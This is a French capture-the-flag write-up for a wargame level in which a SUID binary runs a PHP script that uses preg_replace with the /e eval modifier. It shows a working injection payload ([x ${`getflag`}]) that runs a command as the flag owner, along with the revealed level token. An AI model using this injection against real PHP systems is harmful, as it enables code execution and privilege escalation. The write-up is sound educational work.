# Fichiers et Permissions

```bash
$> pwd
/home/user/level06
$> ls -la
-rwsr-x---+ 1 flag06  level06 7503 Aug 30  2015 level06
-rwxr-x---  1 flag06  level06  356 Mar  5  2016 level06.php
```

On a deux fichiers:
    - level06 est un executable avec droits SUID de flag06
    - level06.php est un script php


# Analyse du fichier

```bash
$> ./level06
PHP Warning:  file_get_contents(): Filename cannot be empty in /home/user/level06/level06.php on line 4
$> echo salut > test
$> ./level06 test
salut
$> cat level06.php
#!/usr/bin/php
<?php
function y($m) { $m = preg_replace("/\./", " x ", $m); $m = preg_replace("/@/", " y", $m); return $m; }
function x($y, $z) { $a = file_get_contents($y); $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); $a = preg_replace("/\[/", "(", $a); $a = preg_replace("/\]/", ")", $a); return $a; }
$r = x($argv[1], $argv[2]); print $r;
?>
```

Level06 prend un fichier en entree et affiche son contenu.
Level06.php est un script php qui fait appel a des notions de regex.
On note la fonction file_get_contents dans level06.php. 
On peut supposer que l'executable level06 lance level06.php

## Que fait le programme ?

Voici le programme level06.php en version plus claire:
```php
#!/usr/bin/php

<?php

function y($m) {
    $m = preg_replace("/\./", " x ", $m);
    $m = preg_replace("/@/", " y", $m);
    return $m;
}

function x($y, $z) {
    $a = file_get_contents($y); 
    $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
    $a = preg_replace("/\[/", "(", $a);
    $a = preg_replace("/\]/", ")", $a);
    return $a;
}

$r = x($argv[1], $argv[2]);
print $r;

?>
```

1. function y

La fonction y remplace dans $m, la string qu'on lui envoie en argument:
    - Les '.' par ' x '
    - Les '@' par ' y'
Elle renvoie la string ainsi modifiee.

2. function x

Recupere le contenu d'un fichier dont le chemin est decrit par y, dans a.

```php
$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
```

C'est cette ligne qui nous interesse le plus.
La premiere expression regex contient un sub pattern dans un autre.
Le premier sub-pattern: `(\[x ... \])`:
    ==> Correspond a [x ...].
Le second sub-pattern: (.*):
    ==> Correspond a n'importe quel charactere
Le \e a la fin permet d'evaluer la string via eval () donc de l'executer --> Faille car injection possible

Si le premier est trouve dans $a, le deuxieme sera injecte dans la seconde expression regex de la ligne a la place de \\2.

Les deux dernieres lignes remplacent les [] par des ()

3. Vision d'ensemble

En resume le script se contente de lire un fichier et d'en modifier certain patterns avant d'afficher le resultat.
Si un pattern specifique est trouve, il est evalue.

# Solution

Comme level06 lance level06.php avec les droits de flag06, et qu'il y a une faille dans level06.php, on peut faire une injection pour executer getflag en tant que flag06.
Il suffit de trouver le bon payload.
Pour que le resulat de getflag soit affiche, il faut qu'il soit transmis a la fonction y() dans la ligne critique:

```php
$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
```

Pour ce faire il faut que le premiere sub-pattern soit repere.
Voici donc notre payload: [x `getflag`]

La string evaluee sera donc le resultat de y("`getflag`").
Les backticks `` permettent de faire une substitution de commande:
getflag sera execute et le resulat viendra se placer a sa place dans la string.

On a un probleme: les backticks a l'interieur de guillemets ne sont pas interpretes comme une substitution de commande.
Pour qu'ils le soient, il faut utiliser ${}, l'interpolation de variable.
Cela change le contexte et rend les backtick a nouveau operationnels. 

Notre payload final est donc: [x ${`getflag`}]

La string evaluee finale sera y("${`getflag`}") --> y("flag").

```bash
$> chmod 777 .
$> echo '[x ${`getflag`}]' > payload
$> chmod 777 payload
$> ./level06 payload
PHP Notice:  Undefined variable: Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
 in /home/user/level06/level06.php(4) : regexp code on line 1
```

Le programme sort une erreur mais on a bien notre token.


# Websites
https://coderpad.io/blog/development/the-complete-guide-to-regular-expressions-regex/
https://stackoverflow.com/questions/16986331/can-someone-explain-the-e-regex-modifier